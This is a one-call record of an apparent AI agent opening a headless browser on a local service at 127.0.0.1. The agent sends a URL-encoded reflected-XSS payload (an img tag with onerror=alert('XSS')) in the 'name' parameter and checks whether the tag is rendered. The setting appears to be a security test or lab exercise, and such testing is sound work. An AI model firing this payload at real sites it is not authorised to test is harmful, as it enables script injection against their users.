# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~30s, headless browser auto-handles alert dialog, check if img tag with onerror is present in DOM after page loads","directly_call_identifier":"browser_verify_xss_longer_timeout","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"ai-browser","timeout":30,"url":"http://127.0.0.1:32798/page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29"}}
```

